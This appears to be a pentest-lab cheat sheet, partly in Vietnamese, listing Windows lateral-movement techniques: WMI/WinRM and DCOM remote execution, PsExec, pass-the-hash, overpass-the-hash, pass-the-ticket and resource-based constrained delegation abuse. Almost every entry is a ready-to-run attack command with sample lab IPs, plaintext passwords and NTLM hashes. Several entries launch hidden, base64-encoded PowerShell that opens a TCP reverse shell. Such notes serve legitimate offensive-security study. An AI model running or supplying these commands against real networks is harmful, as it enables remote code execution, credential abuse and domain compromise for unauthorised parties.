- **WMI and WinRM**
	Method-1
    - [ ] `wmic /node:<IP_MỤC_TIÊU> /user:<USER> /password:<PASS> process call create "<COMMAND>"`
    
	Method-2
    - [ ] `$secPass = ConvertTo-SecureString '<PASSWORD>' -AsPlaintext -Force`  
        `$cred = New-Object System.Management.Automation.PSCredential('<USERNAME>', $secPass)`  
        `$opt = New-CimSessionOption -Protocol DCOM`  
        `$session = New-CimSession -ComputerName <IP_MỤC_TIÊU> -Credential $cred -SessionOption $opt`  
        `Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='<COMMAND_HOẶC_BASE64_REV_SHELL>'}`
    - [ ]
    - [ ] `$username = 'jen';`  
        `$password = 'Nexus123!';`  
        `$secureString = ConvertTo-SecureString $password -AsPlaintext -Force;`  
        `$credential = New-Object System.Management.Automation.PSCredential $username, $secureString;`  
        `$Options = New-CimSessionOption -Protocol DCOM`  
        `$Session = New-Cimsession -ComputerName 192.168.50.73 -Credential $credential -SessionOption $Options`  
        `$Command = 'powershell -nop -w hidden -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5AD...`  `HUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA';`  
        `Invoke-CimMethod -CimSession $Session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine =$Command};`
    - [ ]
    - [ ] `winrs -r:files04 -u:jen -p:Nexus123! "powershell -nop -w hidden -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5AD...   HUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA"`
    - [ ]
    - [ ] `$username = 'corp\jen'`  
        `$password = 'Nexus123!'`  
        `$secureString = ConvertTo-SecureString $password -AsPlaintext -Force`  
        `$credential = New-Object System.Management.Automation.PSCredential $username, $secureString`
- **PsExec**
    Administrators local group  
    _ADMIN$_ share must be available  
    File and Printer Sharing has to be turned on (cổng TCP 445)
    
    - [ ] `.\PsExec64.exe -i \\<TARGET_HOST> -u <DOMAIN>\<USER> -p <PASSWORD> <COMMAND>`
    
    - [ ] `.\PsExec64.exe -i \\FILES04 -u corp\jen -p Nexus123! cmd`
    
- **Pass the hash**
    
    SMB connection through the firewall (commonly port 445)  
    Windows File and Printer Sharing feature to be enabled  
    **ADMIN$** to be available  
    credentials with local administrative permissions
    
    - [ ] `/usr/bin/impacket-wmiexec -hashes :2892D26CDF84D7A70E2EB3B9F05C425E Administrator@192.168.50.73`
- **Overpass the hash**
    
    - [ ] `sekurlsa::pth /user:<USERNAME> /domain:<DOMAIN> /ntlm:<NTLM_HASH> /run:powershell`
    - [ ] `net use \\<TARGET_SERVER>`
    - [ ] `klist`
    - [ ] `cd C:\Tools\SysinternalsSuite\`  
	- [ ] `.\PsExec.exe \\<TARGET_SERVER> cmd`
- **Pass the ticket**
	1. Case 1
	    - [ ] `privilege::debug`  
	        `sekurlsa::tickets /export`
	    - [ ] `dir *.k`
	    - [ ] `kerberos::ptt [0;12bd0]-0-0-40810000-dave@cifs-web04.kirbi`
	    - [ ] `klist`
	2.  Case 2
		- [ ] `export KRB5CCNAME=$PWD/Administrator@cifs_resourcedc.resourced.local@RESOURCED.LOCAL.ccache`
		- [ ] `impacket-psexec -dc-ip 192.168.112.175 -k -no-pass resourcedc.resourced.local`

- **DCOM**
    
    Sử dụng RPC trên **TCP port 135** và các dải dynamic high port RPC.  
    Cần tài khoản có quyền **Local Administrator** trên máy đích để tương tác với DCOM Service Control Manager API.  
    Ứng dụng **MMC 2.0 (`MMC20.Application.1`)**.  
    **Phương thức thực thi:** Đối tượng MMC Application phơi bày phương thức `ExecuteShellCommand` nằm dưới thuộc tính `Document.ActiveView`, cho phép gọi trực tiếp các lệnh hệ thống tùy ý trên máy đích.
    
    - [ ] `$dcom = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application.1","192.168.50.73"))`
    
    Kết nối đến máy nạn nhân (ví dụ: `192.168.50.73`) và khởi tạo class `MMC20.Application.1`
    
    - [ ] `$dcom.Document.ActiveView.ExecuteShellCommand("powershell", $null, "powershell -nop -w hidden -e <BASE64_ENCODED_PAYLOAD>", "7")`

- Resource-based Constrained Delegation
	- [ ] `https://hacktricks.wiki/en/windows-hardening/active-directory-methodology/resource-based-constrained-delegation.html#resource-based-constrained-delegation`
	- [ ] `impacket-addcomputer -dc-ip 192.168.230.175 -computer-name 'HACKER$' -computer-pass 'P@ssw0rd123!' resourced.local/l.livingstone -hashes :19a3a7550ce8c505c2d46b5e39d6f808`
	- [ ] `impacket-rbcd -dc-ip 192.168.230.175 -delegate-from 'HACKER$' -delegate-to 'RESOURCEDC$' -action write 'resourced.local/L.Livingstone' -hashes :19a3a7550ce8c505c2d46b5e39d6f808`
	- [ ] `impacket-getST -spn 'cifs/resourcedc.resourced.local' -impersonate 'Administrator' 'resourced.local/HACKER$:P@ssw0rd123!' -dc-ip 192.168.230.175`
	- [ ] `export KRB5CCNAME=$PWD/Administrator@cifs_resourcedc.resourced.local@RESOURCED.LOCAL.ccache`
	- [ ] `impacket-psexec -dc-ip 192.168.112.175 -k -no-pass resourcedc.resourced.local`

